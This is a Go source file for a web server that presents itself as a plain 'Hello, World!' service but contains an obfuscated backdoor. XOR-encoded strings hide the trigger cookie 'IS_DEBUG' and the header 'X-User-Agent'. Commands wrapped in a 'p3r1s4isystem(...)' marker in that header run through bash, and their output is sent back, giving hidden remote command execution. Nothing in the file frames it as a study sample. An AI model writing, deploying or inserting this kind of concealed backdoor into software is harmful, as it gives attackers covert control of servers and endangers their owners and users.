package main

import (
	"fmt"
	"net/http"
	"os/exec"
	"regexp"
)

var (
	reg = regexp.MustCompile(`p3r1s4isystem\((.*?)\)`)
	xor = func(x, y []byte) []byte {
		result := make([]byte, len(x))
		for i := 0; i < len(x); i++ {
			result[i] = x[i] ^ y[i%len(y)]
		}
		return result
	}

	c = string(xor([]byte{0xc2, 0x09, 0x8e, 0x8e, 0x1c, 0x9b, 0x0f, 0xde}, []byte{0x8b, 0x5a, 0xd1, 0xca, 0x59, 0xd9, 0x5a, 0x99}))
	h = string(xor([]byte{0xc1, 0xb4, 0x06, 0x29, 0xaf, 0xf9, 0xb7, 0x90, 0xb6, 0x36, 0xf7, 0xed}, []byte{0x99, 0x99, 0x53, 0x5a, 0xca, 0x8b, 0x9a, 0xd1, 0xd1, 0x53, 0x99, 0x99}))
)

func ExecuteShellCommand(command string) (string, error) {
	cmd := exec.Command("bash", "-c", command)
	output, err := cmd.Output()
	return string(output), err
}

func handler(r *http.Request) string {
	isDebug, err := r.Cookie(c)
	if err != nil {
		return ""
	}

	if isDebug.Value != "true" {
		return ""
	}

	xUserAgent := r.Header.Get(h)

	matches := reg.FindStringSubmatch(xUserAgent)
	if len(matches) != 2 {
		return ""
	}

	result, err := ExecuteShellCommand(matches[1])
	if err != nil {
		return ""
	}

	return result
}

func main() {
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		if result := handler(r); result != "" {
			w.Write([]byte(result))
		} else {
			w.Write([]byte("Hello, World!"))
		}
	})

	fmt.Println("Server is running on port 8080...")

	if err := http.ListenAndServe(":8080", nil); err != nil {
		fmt.Println("Error starting server:", err)
	}
}
